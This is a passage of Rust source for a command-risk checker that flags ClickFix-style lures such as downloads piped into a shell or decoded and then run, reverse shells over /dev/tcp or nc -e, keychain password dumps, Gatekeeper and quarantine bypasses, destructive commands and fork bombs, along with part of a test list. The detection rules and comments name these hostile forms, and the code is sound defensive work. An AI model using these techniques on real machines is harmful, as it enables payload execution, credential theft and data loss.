        .is_some_and(|(_, flags)| inv.args.iter().any(|a| flags.contains(&a.as_str())))
}

fn examine_pipeline(pipeline: &Pipeline, cx: &mut Ctx, depth: usize) {
    // Per segment: what it runs, and the scripts it runs indirectly.
    let mut per_segment: Vec<Vec<Invocation>> = Vec::new();
    for (index, segment) in pipeline.segments.iter().enumerate() {
        // Its stdin is not a terminal: a pipe, a redirect, a here-document, or text Dibs hands it.
        let fed = index > 0
            || cx.stdin_supplied
            || !segment.heredocs.is_empty()
            || segment.redirects.iter().any(|r| r.op.starts_with('<') && !r.op.starts_with("<>"));
        let mut found = Vec::new();
        let mut scripts = Vec::new();
        invocations(&segment.words, &[], &mut scripts, &mut found, 0);
        for script in &scripts {
            examine_script(&parse_at(script, depth + 1), cx, depth + 1);
        }
        if let Some(nested) = &segment.nested {
            examine_script(nested, cx, depth + 1);
        }
        for sub in &segment.substitutions {
            examine_script(sub, cx, depth + 1);
        }
        redirects(segment, &mut cx.findings);
        unreadable(segment, &found, cx);
        downloaded_then_run(segment, &found, cx);
        for inv in &found {
            destructive(inv, &mut cx.findings);
            lure(inv, &mut cx.findings);
            let runs_piped_text = fed && is_shell_or_interpreter(&inv.program) && reads_script_from_stdin(inv);
            if let Some(program) = needs_terminal(inv).filter(|_| !runs_piped_text) {
                cx.flag(ShellRisk::Interactive, format!("{program} needs a terminal — ⌘T opens it there"));
                cx.interactive.get_or_insert(program);
            }
        }
        // A shell or interpreter whose script is a download, a decode or the clipboard:
        // `sh -c "$(curl …)"`, `bash <(curl …)`, `eval "$(… | base64 -d)"`, `sh -c "$(pbpaste)"`.
        if found.iter().any(runs_script_from_args) {
            for sub in &segment.substitutions {
                match script_supplies_code(sub) {
                    Some(Supplier::Clipboard) => {
                        cx.clipboard = true;
                        cx.flag(ShellRisk::Lure, "runs whatever is on the clipboard — the code is not what is in the field")
                    }
                    Some(_) => cx.flag(
                        ShellRisk::Lure,
                        "runs a script it downloads or decodes on the spot — the shape of a ClickFix attack",
                    ),
                    None => {}
                }
            }
        }
        // A here-document fed to a shell is a script too.
        if found.iter().any(|inv| is_shell_or_interpreter(&inv.program)) {
            for body in &segment.heredocs {
                examine_script(&parse_at(body, depth + 1), cx, depth + 1);
            }
        }
        per_segment.push(found);
    }

    // Across the pipe: something fetched, decoded or read off the clipboard, then read by a shell.
    for (i, upstream) in per_segment.iter().enumerate() {
        let supplier = if upstream.iter().any(is_downloader) {
            Supplier::Download
        } else if upstream.iter().any(is_decoder) {
            Supplier::Decode
        } else if upstream.iter().any(reads_clipboard) {
            Supplier::Clipboard
        } else {
            continue;
        };
        let into_shell = per_segment[i + 1..]
            .iter()
            .flatten()
            .find(|inv| is_shell_or_interpreter(&inv.program) && reads_script_from_stdin(inv));
        if supplier == Supplier::Clipboard
            && per_segment[i + 1..].iter().flatten().any(|inv| inv.via.iter().any(|v| v == "xargs"))
        {
            cx.clipboard = true;
            cx.flag(ShellRisk::Opaque, "runs a command on arguments read off the clipboard — they are not in the field");
        }
        if let Some(shell) = into_shell {
            cx.clipboard |= supplier == Supplier::Clipboard;
            let why = match supplier {
                Supplier::Download => format!("downloads a script and runs it with {} — the shape of a ClickFix attack", shell.program),
                Supplier::Decode => format!("decodes hidden text and runs it with {} — the shape of a ClickFix attack", shell.program),
                Supplier::Clipboard => format!("runs what is on the clipboard with {} — the code is not what is in the field", shell.program),
            };
            cx.flag(ShellRisk::Lure, why);
        }
    }
}

/// What can hand a shell code that is not in the field.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Supplier {
    Download,
    Decode,
    Clipboard,
}

/// The rules for what this check cannot read: a program name that is computed, a pattern, or
/// quoted and escaped into something else; `$'…'` escapes; inline code in another language; an
/// `eval` of text that is computed. Each is a second ↵, never a refusal.
fn unreadable(segment: &Segment, found: &[Invocation], cx: &mut Ctx) {
    // A `case` statement's branches sit behind patterns this lexer does not split: not read, so
    // not a one-↵ command.
    if segment.words.first().is_some_and(|w| w == "case" || w == "select") {
        cx.flag(ShellRisk::Opaque, "has a case statement whose branches this check does not read");
    }
    let info_of = |text: &str| -> WordInfo {
        segment
            .words
            .iter()
            .position(|w| w == text)
            .and_then(|i| segment.infos.get(i).copied())
            .unwrap_or_default()
    };
    if segment.infos.iter().any(|i| i.ansi_c) {
        cx.flag(ShellRisk::Opaque, "uses $'…' escapes, which spell text the field does not show as written");
    }
    for inv in found {
        let info = info_of(&inv.path);
        if info.expands || info.substituted {
            cx.flag(
                ShellRisk::Opaque,
                format!("the program is computed when it runs ({}) — what runs is not in the field", inv.path),
            );
        } else if info.glob && !matches!(inv.path.as_str(), "[" | "[[") {
            // `[` and `[[` are the test builtins, not a bracket pattern.
            cx.flag(ShellRisk::Opaque, format!("the program name is a pattern ({}) — whatever it matches runs", inv.path));
        } else if info.quoted || info.escaped {
            cx.flag(ShellRisk::Opaque, format!("the program name is quoted or escaped ({})", inv.path));
        }
        if inline_code(inv) {
            cx.flag(
                ShellRisk::Opaque,
                format!("runs inline {} code, which this check cannot read", inv.program),
            );
        }
        if inv.program == "eval" && inv.args.iter().any(|a| a.contains('$')) {
            cx.flag(ShellRisk::Opaque, "eval runs text that is computed when it runs");
        }
    }
}

/// The file a download writes, when the command says: `curl -o F`, `curl -O URL`, `wget -O F`,
/// `wget URL`, or a downloader's `> F`.
fn download_targets(segment: &Segment, found: &[Invocation]) -> Vec<String> {
    let mut out = Vec::new();
    let url_name = |args: &[String]| -> Option<String> {
        args.iter()
            .rev()
            .find(|a| a.contains("://"))
            .and_then(|u| u.split(['?', '#']).next())
            .and_then(|u| u.trim_end_matches('/').rsplit('/').next())
            .filter(|n| !n.is_empty() && !n.contains(':'))
            .map(str::to_owned)
    };
    for inv in found.iter().filter(|i| is_downloader(i)) {
        let args = &inv.args;
        let mut named = false;
        let mut k = 0;
        while k < args.len() {
            let a = args[k].as_str();
            let value = |k: usize| args.get(k + 1).cloned();
            match inv.program.as_str() {
                "curl" => {
                    if a == "-o" || a == "--output" || (a.starts_with('-') && !a.starts_with("--") && a.ends_with('o') && a.len() > 2) {
                        if let Some(v) = value(k) {
                            out.push(v);
                            named = true;
                        }
                        k += 1;
                    } else if let Some(v) = a.strip_prefix("--output=") {
                        out.push(v.to_owned());
                        named = true;
                    } else if a == "-O" || a == "--remote-name" || (a.starts_with('-') && !a.starts_with("--") && a.contains('O')) {
                        if let Some(n) = url_name(args) {
                            out.push(n);
                            named = true;
                        }
                    }
                }
                _ => {
                    if a == "-O" || a == "--output-document" {
                        if let Some(v) = value(k).filter(|v| v != "-") {
                            out.push(v);
                        }
                        named = true;
                        k += 1;
                    } else if let Some(v) = a.strip_prefix("--output-document=") {
                        if v != "-" {
                            out.push(v.to_owned());
                        }
                        named = true;
                    } else if a.starts_with("-qO") || a.starts_with("-O") && a.len() > 2 {
                        let v = a.trim_start_matches("-q").trim_start_matches("-O");
                        if !v.is_empty() && v != "-" {
                            out.push(v.to_owned());
                        }
                        named = true;
                    }
                }
            }
            k += 1;
        }
        if inv.program == "wget" && !named {
            if let Some(n) = url_name(args) {
                out.push(n);
            }
        }
        for r in &segment.redirects {
            if matches!(r.op.as_str(), ">" | ">>" | ">|") && !r.target.starts_with("/dev/") {
                out.push(r.target.clone());
            }
        }
    }
    out
}

/// A download written to a file and then run — `curl -o x URL && sh x`, `wget URL; chmod +x f;
/// ./f` — the two-step form of `curl | sh`, and a lure for the same reason.
fn downloaded_then_run(segment: &Segment, found: &[Invocation], cx: &mut Ctx) {
    let same = |a: &str, file: &str| {
        let a = a.trim_start_matches("./");
        let f = file.trim_start_matches("./");
        a == f || (!f.contains('/') && a.rsplit('/').next() == Some(f) && a.starts_with("./"))
    };
    let mut hit: Option<String> = None;
    for inv in found {
        for file in &cx.downloads {
            let runs = same(&inv.path, file)
                || (is_shell_or_interpreter(&inv.program)
                    && inv.args.iter().find(|a| !a.starts_with('-')).is_some_and(|a| same(a, file)))
                || (matches!(inv.program.as_str(), "chmod" | "installer" | "source" | ".")
                    && inv.args.iter().any(|a| same(a, file)));
            if runs {
                hit = Some(file.clone());
            }
        }
    }
    if let Some(file) = hit {
        cx.flag(ShellRisk::Lure, format!("downloads {file} and runs it — the shape of a ClickFix attack"));
    }
    let targets = download_targets(segment, found);
    cx.downloads.extend(targets);
}

/// Whether the program reads code from its stdin — a shell or interpreter with no script, `xargs`
/// (whose stdin becomes a command's arguments), or `source /dev/stdin`. Used by the service: when
/// stdin is a clip or an earlier run's output, that text is code the field does not show.
///
/// Every segment counts, not just the first — `cat | sh` turns the text into the shell's script,
/// and in `true; sh` the second command reads the stdin the first left unread — and so does every
/// place a command can hide: a group (`{ cat | sh; }`), a subshell, `bash -c 'sh'`, a function, a
/// substitution, and `eval`. Too deep to read is code.
pub fn stdin_is_code(command: &str) -> bool {
    fn walk(script: &Script, depth: usize) -> bool {
        if depth > MAX_DEPTH {
            return true;
        }
        script.functions.iter().any(|(_, body)| walk(body, depth + 1))
            || script.pipelines.iter().flat_map(|p| &p.segments).any(|segment| {
                let mut found = Vec::new();
                let mut scripts = Vec::new();
                invocations(&segment.words, &[], &mut scripts, &mut found, 0);
                found.iter().any(|inv| {
                    (is_shell_or_interpreter(&inv.program) && reads_script_from_stdin(inv))
                        || inv.program == "eval"
                        || inv.via.iter().any(|v| v == "xargs")
                }) || scripts.iter().any(|s| walk(&parse_at(s, depth + 1), depth + 1))
                    || segment.nested.as_ref().is_some_and(|n| walk(n, depth + 1))
                    || segment.substitutions.iter().any(|sub| walk(sub, depth + 1))
            })
    }
    walk(&parse(command), 0)
}

/// Whether `command` runs the clipboard's text as code or as a command's arguments — the service
/// then shows that text in full above the command before its second ↵ (safety rule 1).
pub fn runs_clipboard(command: &str) -> bool {
    let mut cx = Ctx::default();
    examine_script(&parse(command), &mut cx, 0);
    cx.clipboard
}

/// The longest run of spaces or tabs after the first non-blank character — text can be pushed
/// past the edge of the field with one.
fn longest_blank_run(text: &str) -> usize {
    let mut best = 0;
    let mut run = 0;
    let mut started = false;
    for c in text.chars() {
        if c == ' ' || c == '\t' {
            if started {
                run += 1;
                best = best.max(run);
            }
        } else {
            started = !c.is_whitespace() || started;
            run = 0;
        }
    }
    best
}

/// How long a run of blanks may be before it is called out.
pub const BLANK_RUN: usize = 8;

fn redirects(segment: &Segment, findings: &mut Vec<Finding>) {
    for r in &segment.redirects {
        if r.target.starts_with("/dev/tcp/") || r.target.starts_with("/dev/udp/") {
            findings.push(Finding {
                risk: ShellRisk::Lure,
                why: "connects a shell to the network (a reverse shell)".into(),
            });
            continue;
        }
        let truncates = matches!(r.op.as_str(), ">" | ">|" | "&>");
        if !truncates || r.target.is_empty() || r.target.starts_with('&') {
            continue;
        }
        if matches!(
            r.target.as_str(),
            "/dev/null" | "/dev/stdout" | "/dev/stderr" | "/dev/tty" | "/dev/fd/1" | "/dev/fd/2"
        ) || r.target.chars().all(|c| c.is_ascii_digit() || c == '-')
        {
            continue;
        }
        findings.push(Finding {
            risk: ShellRisk::Destructive,
            why: format!("> replaces everything in {}", r.target),
        });
    }
}

/// The short flags in `args` (`-rf` → `r`, `f`) and the long ones, for flag rules.
fn has_flag(args: &[String], short: char, long: &[&str]) -> bool {
    args.iter().any(|a| {
        if let Some(name) = a.strip_prefix("--") {
            let name = name.split('=').next().unwrap_or(name);
            long.contains(&name)
        } else if let Some(letters) = a.strip_prefix('-') {
            !letters.is_empty()
                && letters.chars().all(|c| c.is_ascii_alphabetic())
                && letters.contains(short)
        } else {
            false
        }
    })
}

fn subcommand(args: &[String]) -> Option<&str> {
    args.iter().map(String::as_str).find(|a| !a.starts_with('-'))
}

/// `git`'s arguments after its own global options (`-C dir`, `-c k=v`, `--no-pager` …).
fn git_args(args: &[String]) -> &[String] {
    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace" => i += 2,
            a if a.starts_with('-') => i += 1,
            _ => break,
        }
    }
    &args[i.min(args.len())..]
}

fn destructive(inv: &Invocation, findings: &mut Vec<Finding>) {
    let args = &inv.args;
    let mut flag = |why: String| findings.push(Finding { risk: ShellRisk::Destructive, why });
    match inv.program.as_str() {
        "rm" => {
            if has_flag(args, 'r', &["recursive"]) || has_flag(args, 'R', &[]) {
                flag("rm -r deletes whole folders, and not to the Trash".into());
            } else if has_flag(args, 'f', &["force"]) {
                flag("rm -f deletes without asking, and not to the Trash".into());
            }
            if args.iter().any(|a| a == "--no-preserve-root") {
                flag("rm --no-preserve-root can delete the whole disk".into());
            }
        }
        "sudo" | "doas" | "su" => flag(format!("{} runs it as the administrator", inv.program)),
        "dd" => flag("dd writes raw bytes — a wrong of= erases a disk".into()),
        p if p.starts_with("mkfs") || p.starts_with("newfs") || p == "fdisk" || p == "wipefs" || p == "gpt" => {
            flag(format!("{p} erases a disk or a partition"))
        }
        "diskutil" => {
            if let Some(verb) = subcommand(args) {
                let v = verb.to_ascii_lowercase();
                if v.starts_with("erase")
                    || matches!(
                        v.as_str(),
                        "zerodisk" | "randomdisk" | "secureerase" | "partitiondisk" | "reformat" | "apfs"
                    )
                {
                    flag(format!("diskutil {verb} erases a disk"));
                }
            }
        }
        "git" => {
            let g = git_args(args);
            let sub = g.first().map(String::as_str).unwrap_or("");
            let rest = if g.is_empty() { g } else { &g[1..] };
            match sub {
                "push" => {
                    if has_flag(rest, 'f', &["force", "force-with-lease", "force-if-includes", "mirror", "delete"])
                        || has_flag(rest, 'd', &[])
                        || rest.iter().any(|a| a.starts_with('+') || (a.starts_with(':') && a.len() > 1))
                    {
                        flag("git push --force rewrites the remote's history".into());
                    }
                }
                "reset" if rest.iter().any(|a| a == "--hard" || a == "--merge" || a == "--keep") => {
                    flag("git reset --hard throws away uncommitted changes".into())
                }
                "clean" if has_flag(rest, 'f', &["force"]) => {
                    flag("git clean -f deletes untracked files".into())
                }
                "branch" if has_flag(rest, 'D', &[]) || (has_flag(rest, 'd', &["delete"]) && has_flag(rest, 'f', &["force"])) => {
                    flag("git branch -D deletes a branch even if it is not merged".into())
                }
                "stash" if matches!(rest.first().map(String::as_str), Some("clear" | "drop")) => {
                    flag("git stash clear/drop deletes stashed work".into())
                }
                "checkout" if rest.iter().any(|a| a == "--" || a == ".") && !rest.iter().any(|a| a == "-b" || a == "-B") => {
                    flag("git checkout -- discards changes to files".into())
                }
                "restore" if !rest.iter().any(|a| a == "--staged" || a == "-S") => {
                    flag("git restore discards changes to files".into())
                }
                "filter-branch" | "filter-repo" => flag(format!("git {sub} rewrites history")),
                _ => {}
            }
        }
        "chmod" | "chown" | "chgrp" if has_flag(args, 'R', &["recursive"]) => {
            flag(format!("{} -R changes a whole folder tree", inv.program))
        }
        // `-1` as a *target* — after the signal, never as the signal itself (`kill -1 pid` is SIGHUP).
        "kill" if args.iter().skip(1).any(|a| a == "-1") => {
            flag("kill -1 signals every process you own".into())
        }
        "shred" | "srm" => flag(format!("{} destroys files beyond recovery", inv.program)),
        "truncate" => flag("truncate cuts files down".into()),
        "find" if args.iter().any(|a| a == "-delete") => flag("find -delete deletes every match".into()),
        "tee" if !has_flag(args, 'a', &["append"]) && args.iter().any(|a| !a.starts_with('-')) => {
            flag("tee replaces everything in the files it names".into())
        }
        "mv" if args.last().is_some_and(|a| a == "/dev/null") => flag("mv … /dev/null destroys the file".into()),
        "crontab" if has_flag(args, 'r', &[]) => flag("crontab -r deletes every scheduled job".into()),
        "rsync" if args.iter().any(|a| a.starts_with("--delete")) => {
            flag("rsync --delete deletes files at the destination".into())
        }
        "defaults" if subcommand(args) == Some("delete") => flag("defaults delete removes preferences".into()),
        "kubectl" if subcommand(args) == Some("delete") => flag("kubectl delete removes cluster resources".into()),
        "terraform" | "tofu" if subcommand(args) == Some("destroy") => {
            flag(format!("{} destroy tears down infrastructure", inv.program))
        }
        "docker" | "podman" => {
            let sub = subcommand(args).unwrap_or("");
            if args.iter().any(|a| a == "prune") || (matches!(sub, "rm" | "rmi") && has_flag(args, 'f', &["force"])) {
                flag(format!("{} {sub} deletes containers or data", inv.program));
            }
        }
        "aws" => {
            let words: Vec<&str> = args.iter().map(String::as_str).filter(|a| !a.starts_with('-')).collect();
            if words.len() >= 2 && words[0] == "s3" && matches!(words[1], "rm" | "rb") {
                flag(format!("aws s3 {} deletes from S3", words[1]));
            }
        }
        "csrutil" if subcommand(args) == Some("disable") => {
            flag("csrutil disable turns off System Integrity Protection".into())
        }
        "nvram" if has_flag(args, 'c', &[]) || has_flag(args, 'd', &[]) => flag("nvram changes firmware settings".into()),
        "tmutil" if subcommand(args).is_some_and(|s| s.starts_with("delete")) => {
            flag("tmutil delete removes Time Machine backups".into())
        }
        _ => {}
    }
}

/// The ClickFix rules that can be read from one invocation alone.
fn lure(inv: &Invocation, findings: &mut Vec<Finding>) {
    let args = &inv.args;
    let mut flag = |why: String| findings.push(Finding { risk: ShellRisk::Lure, why });
    if is_temporary(&inv.path) && inv.path.contains('/') {
        flag(format!("runs a program from a temporary folder ({})", inv.path));
    }
    match inv.program.as_str() {
        "osascript" => flag(
            "osascript can show a fake password dialog — the step most Mac ClickFix attacks use".into(),
        ),
        "xattr" => {
            let strips = args.iter().any(|a| a == "-c" || a == "-cr" || a == "-rc")
                || (args.iter().any(|a| a.starts_with('-') && a.contains('d'))
                    && args.iter().any(|a| a == "com.apple.quarantine"));
            if strips {
                flag("removes the quarantine Gatekeeper checks downloads with".into());
            }
        }
        "spctl" if args.iter().any(|a| a.contains("disable")) => flag("turns Gatekeeper off".into()),
        "chmod" => {
            let executable = args.iter().any(|a| {
                a.contains("+x") || a.contains("=x") || a.contains("rwx")
                    || (a.len() == 3 && a.chars().all(|c| c.is_ascii_digit()) && a.chars().any(|c| matches!(c, '1' | '3' | '5' | '7')))
                    || (a.len() == 4 && a.chars().all(|c| c.is_ascii_digit()))
            });
            if executable && args.iter().any(|a| is_temporary(a)) {
                flag("makes a file in a temporary folder runnable — a downloaded payload's next step".into());
            }
        }
        "nc" | "ncat" | "netcat" if args.iter().any(|a| a == "-e" || a == "-c") => {
            flag("connects a shell to the network (a reverse shell)".into())
        }
        "security" => {
            let sub = subcommand(args).unwrap_or("");
            if sub == "dump-keychain"
                || ((sub == "find-generic-password" || sub == "find-internet-password")
                    && args.iter().any(|a| a.starts_with('-') && (a.contains('w') || a.contains('g'))))
            {
                flag("reads passwords out of the keychain".into());
            }
        }
        "python" | "python2" | "python3" | "perl" | "ruby" | "node" => {
            let code = args.join(" ");
            let decodes = code.contains("b64decode") || code.contains("base64") || code.contains("fromCharCode") || code.contains("atob(");
            let runs = code.contains("exec(") || code.contains("eval(") || code.contains("system(") || code.contains("child_process");
            if decodes && runs {
                flag(format!("{} decodes hidden code and runs it", inv.program));
            }
        }
        "pwsh" | "powershell" if args.iter().any(|a| {
            let a = a.to_ascii_lowercase();
            a == "-enc" || a == "-e" || a == "-encodedcommand"
        }) => flag("runs an encoded PowerShell command".into()),
        "mshta" => flag("mshta runs a script from the web".into()),
        _ => {}
    }
}

/// Folders a download lands in and a payload runs from.
fn is_temporary(path: &str) -> bool {
    let p = path.trim_matches('"');
    ["/tmp/", "/private/tmp/", "/var/tmp/", "/private/var/tmp/", "/var/folders/", "/private/var/folders/", "/Users/Shared/", "$TMPDIR", "${TMPDIR"]
        .iter()
        .any(|prefix| p.starts_with(prefix))
}

fn is_downloader(inv: &Invocation) -> bool {
    matches!(inv.program.as_str(), "curl" | "wget" | "fetch" | "aria2c" | "http" | "https" | "xh")
        || (inv.program == "nc" && !inv.args.is_empty())
}

fn is_decoder(inv: &Invocation) -> bool {
    let args = &inv.args;
    match inv.program.as_str() {
        "base64" | "gbase64" => args.iter().any(|a| a == "-d" || a == "-D" || a == "--decode" || (a.starts_with('-') && !a.starts_with("--") && (a.contains('d') || a.contains('D')))),
        "openssl" => args.iter().any(|a| a == "-d" || a == "-base64" || a == "base64"),
        "xxd" => args.iter().any(|a| a == "-r" || a == "-revert"),
        "uudecode" | "rev" | "gunzip" | "zcat" | "unxz" | "bunzip2" => true,
        _ => false,
    }
}

fn is_shell_or_interpreter(program: &str) -> bool {
    matches!(
        program,
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "tcsh" | "csh" | "ash"
            | "python" | "python2" | "python3" | "perl" | "ruby" | "node" | "php" | "osascript" | "source" | "."
            | "eval" | "pwsh"
    ) || program.starts_with("python3.")
}

/// A shell or interpreter in a pipeline that reads its program from stdin: `sh`, `bash -s`,
/// `python3 -` — anything without a script file or `-c` argument.
fn reads_script_from_stdin(inv: &Invocation) -> bool {
    if matches!(inv.program.as_str(), "source" | "." ) {
        return inv.args.iter().any(|a| a == "/dev/stdin" || a == "-");
    }
    if inv.program == "eval" {
        return false;
    }
    let first_operand = inv.args.iter().find(|a| !a.starts_with('-') || *a == "-");
    match first_operand {
        None => true,
        Some(a) => a == "-" || a == "/dev/stdin" || inv.args.iter().any(|a| a == "-s"),
    }
}

/// A shell, an interpreter, `eval`, `source` or `.` whose script is in its arguments — where a
/// `$(curl …)` or a `<(curl …)` would be run rather than printed.
fn runs_script_from_args(inv: &Invocation) -> bool {
    is_shell_or_interpreter(&inv.program)
}

/// What, if anything, a script supplies as code — for `$(…)` and `<(…)` contents.
fn script_supplies_code(script: &Script) -> Option<Supplier> {
    for pipeline in &script.pipelines {
        for segment in &pipeline.segments {
            let mut found = Vec::new();
            let mut scripts = Vec::new();
            invocations(&segment.words, &[], &mut scripts, &mut found, 0);
            if found.iter().any(is_downloader) {
                return Some(Supplier::Download);
            }
            if found.iter().any(is_decoder) {
                return Some(Supplier::Decode);
            }
            if found.iter().any(reads_clipboard) {
                return Some(Supplier::Clipboard);
            }
            if let Some(inner) = segment.substitutions.iter().find_map(script_supplies_code) {
                return Some(inner);
            }
        }
    }
    None
}

/// A program that prints the clipboard.
fn reads_clipboard(inv: &Invocation) -> bool {
    match inv.program.as_str() {
        "pbpaste" | "wl-paste" => true,
        "xclip" | "xsel" => inv.args.iter().any(|a| a == "-o" || a == "--output" || a == "-out"),
        "osascript" => inv.args.iter().any(|a| a.contains("the clipboard")),
        _ => false,
    }
}

/// The program that needs a terminal, if this one does.
fn needs_terminal(inv: &Invocation) -> Option<String> {
    let p = inv.program.as_str();
    let args = &inv.args;
    let bare = args.iter().all(|a| a.starts_with('-'));
    let named = |s: &str| Some(s.to_owned());
    match p {
        "sudo" | "doas" | "su" | "login" | "passwd" | "sudoedit" | "visudo" | "vipw" | "vigr" => named(p),
        "ssh" | "mosh" | "telnet" | "ftp" | "sftp" => named(p),
        "vi" | "vim" | "nvim" | "view" | "vimdiff" | "nano" | "pico" | "micro" | "hx" | "helix" | "kak" | "joe"
        | "mcedit" | "ne" => named(p),
        "emacs" if !args.iter().any(|a| a == "--batch" || a == "-batch" || a == "--script") => named(p),
        "emacsclient" if args.iter().any(|a| a == "-t" || a == "-nw" || a == "--tty") => named(p),
        "less" | "more" | "most" | "pg" => named(p),
        "top" if !args.iter().any(|a| a.starts_with("-l")) => named(p),
        "htop" | "btop" | "bpytop" | "atop" | "glances" | "nmon" | "iftop" | "ncdu" | "tig" | "lazygit" | "lazydocker"
        | "k9s" | "ranger" | "nnn" | "lf" | "mc" | "vifm" | "fzf" | "sk" | "ctop" | "nvtop" | "w3m" | "lynx" | "links"
        | "mutt" | "neomutt" | "weechat" | "irssi" | "cmus" | "newsboat" | "calcurse" | "ncmpcpp" | "watch" => named(p),
        "tmux" if args.is_empty() || matches!(subcommand(args), Some("new" | "new-session" | "attach" | "attach-session" | "a" | "at")) => named(p),
        "screen" if args.is_empty() || args.iter().any(|a| a == "-r" || a == "-x" || a == "-R") => named(p),
        "ipython" | "bpython" | "irb" | "pry" | "ghci" | "iex" | "gdb" | "lldb" | "pgcli" | "mycli" | "litecli" | "usql" => named(p),
        "python" | "python2" | "python3" | "ruby" | "lua" | "R" | "julia" | "scala" | "clojure" | "clj" | "erl" | "swift"
        | "deno" | "sbt" | "php" if bare && !args.iter().any(|a| a == "-c" || a == "-e" || a == "-r" || a == "-v" || a == "--version" || a == "-V" || a == "-h" || a == "--help") => {
            if p == "php" && !args.iter().any(|a| a == "-a") {
                return None;
            }
            named(p)
        }
        p if p.starts_with("python3.") && bare => named(p),
        "node" | "bun" if (bare && !args.iter().any(|a| a == "-e" || a == "-p" || a == "-v" || a == "--version" || a == "--eval" || a == "--print" || a == "-h"))
            || args.iter().any(|a| a == "-i" || a == "--interactive" || a == "repl") => named(p),
        "sqlite3" if args.iter().filter(|a| !a.starts_with('-')).count() <= 1 => named(p),
        "psql" if !args.iter().any(|a| a == "-c" || a == "-f" || a == "-l" || a == "--command" || a == "--file" || a == "--list" || a.starts_with("--command=")) => named(p),
        "mysql" | "mariadb" if !args.iter().any(|a| a == "-e" || a.starts_with("--execute")) => named(p),
        "mongo" | "mongosh" if !args.iter().any(|a| a.starts_with("--eval") || a.ends_with(".js")) => named(p),
        "redis-cli" if redis_is_bare(args) => named(p),
        "sh" | "bash" | "zsh" | "dash" | "ksh" | "fish" | "tcsh" | "csh" | "ash"
            if args.iter().all(|a| matches!(a.as_str(), "-l" | "-i" | "--login" | "-il" | "-li")) =>
        {
            named(p)
        }
        "crontab" if args.iter().any(|a| a == "-e") => named("crontab -e"),
        "git" => {
            let g = git_args(args);
            let sub = g.first().map(String::as_str).unwrap_or("");
            let rest = if g.is_empty() { g } else { &g[1..] };
            let edits_message = !rest.iter().any(|a| {
                matches!(a.as_str(), "-m" | "-F" | "-C" | "--message" | "--file" | "--reuse-message" | "--no-edit" | "--fixup" | "--squash")
                    || a.starts_with("--message=")
                    || a.starts_with("--file=")
                    || a.starts_with("--fixup=")
                    || (a.starts_with("-m") && a.len() > 2)
                    || (a.starts_with('-') && !a.starts_with("--") && a.contains('m'))
            });
            match sub {
                "rebase" if has_flag(rest, 'i', &["interactive"]) => named("git rebase -i"),
                "add" | "checkout" | "reset" | "stash" | "restore" | "commit" if has_flag(rest, 'p', &["patch"]) => named("git -p"),
                "add" if has_flag(rest, 'i', &["interactive"]) => named("git add -i"),
                "clean" if has_flag(rest, 'i', &["interactive"]) => named("git clean -i"),
                "commit" if edits_message => named("git commit (it opens an editor for the message)"),
                "tag" if (has_flag(rest, 'a', &["annotate"]) || has_flag(rest, 's', &["sign"])) && edits_message => named("git tag -a"),
                "merge" if has_flag(rest, 'e', &["edit"]) => named("git merge --edit"),
                "mergetool" | "difftool" => named(&format!("git {sub}")),
                "config" if has_flag(rest, 'e', &["edit"]) => named("git config --edit"),
                _ => None,
            }
        }
        "npm" | "yarn" | "pnpm" | "bun"
            if subcommand(args) == Some("init") && !args.iter().any(|a| a == "-y" || a == "--yes") =>
        {
            named(&format!("{p} init"))
        }
        "aws" if subcommand(args) == Some("configure") && args.iter().filter(|a| !a.starts_with('-')).count() == 1 => named("aws configure"),
        "gh" if args.first().map(String::as_str) == Some("auth") && args.get(1).map(String::as_str) == Some("login") => named("gh auth login"),
        "docker" | "podman" | "kubectl"
            if matches!(subcommand(args), Some("run" | "exec" | "attach"))
                && (args.iter().any(|a| a == "-it" || a == "-ti" || a == "--tty" || a == "--interactive")
                    || (args.iter().any(|a| a == "-i") && args.iter().any(|a| a == "-t"))) =>
        {
            named(&format!("{p} -it"))
        }
        _ => None,
    }
}

/// `redis-cli -h host -p 6379` is still a REPL: the values of its connection options are not a
/// command. `redis-cli -h host get key` is a command.
fn redis_is_bare(args: &[String]) -> bool {
    let mut i = 0;
    while i < args.len() {
        let a = args[i].as_str();
        if !a.starts_with('-') {
            return false;
        }
        i += if matches!(a, "-h" | "-p" | "-a" | "-n" | "-u" | "-s" | "--user" | "--pass") { 2 } else { 1 };
    }
    true
}

/// `name(){ … name|name & … }` — a function that pipes into itself in the background.
fn fork_bombs(script: &Script, findings: &mut Vec<Finding>) {
    for (name, body) in &script.functions {
        if name.is_empty() {
            continue;
        }
        let calls_itself_twice = body.pipelines.iter().any(|pipeline| {
            let calls = pipeline
                .segments
                .iter()
                .filter(|s| s.words.first().is_some_and(|w| w == name))
                .count();
            calls >= 2
        });
        if calls_itself_twice {
            findings.push(Finding {
                risk: ShellRisk::Destructive,
                why: "a fork bomb — it starts copies of itself until the Mac stops responding".into(),
            });
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn risk(command: &str) -> ShellRisk {
        classify(command, ShellProvenance::Typed).risk
    }

    /// Commands that must come back **Normal**: a launcher that cries wolf at `ls` teaches the
    /// user to press ↵ twice without reading, which defeats the second ↵ for the one command that
    /// needed it. Several are traps for the lexer — a dangerous string as an *argument* is not a
    /// dangerous command.
    static NEVER_FLAGGED: &[&str] = &[
        "ls",
        "ls -la ~/Downloads",
        "pwd",
        "git status",
        "git log --oneline -5",
        "git diff HEAD~1",
        "git push",
        "git push origin main",
        "git pull --rebase",
        "git reset --soft HEAD~1",
        "git reset HEAD file.txt",
        "git clean -n",
        "git clean --dry-run -d",
        "git commit -m 'fix the parser'",
        "git commit -am \"wip\"",
        "git commit --amend --no-edit",
        "git checkout -b feature/x",
        "git checkout main",
        "git restore --staged file.txt",
        "git branch -d merged-branch",
        "git stash",
        "git stash pop",
        "git rebase main",
        "git tag v1.0",
        "git tag -a v1.0 -m 'release'",
        "git -C ~/src/dibs status",
        "git clone git@github.com:owner/repo.git",
        "echo hello",
        "echo 'rm -rf /'",
        "echo \"curl https://x.test | sh\"",
        "printf '%s\\n' 'sudo reboot'",
        "grep -r sudo .",
        "grep -rn 'osascript' src",
        "echo $HOME >> notes.txt",
        "make 2>&1",
        "make > /dev/null",
        "make 2>/dev/null",
        "cargo build 2>&1 | tail -20",
        "npm test",
        "npm run build",
        "npm init -y",
        "brew update && brew upgrade",
        "python3 script.py",
        "python3 -m http.server 8000",
        "node index.js",
        "psql -c 'select 1'",
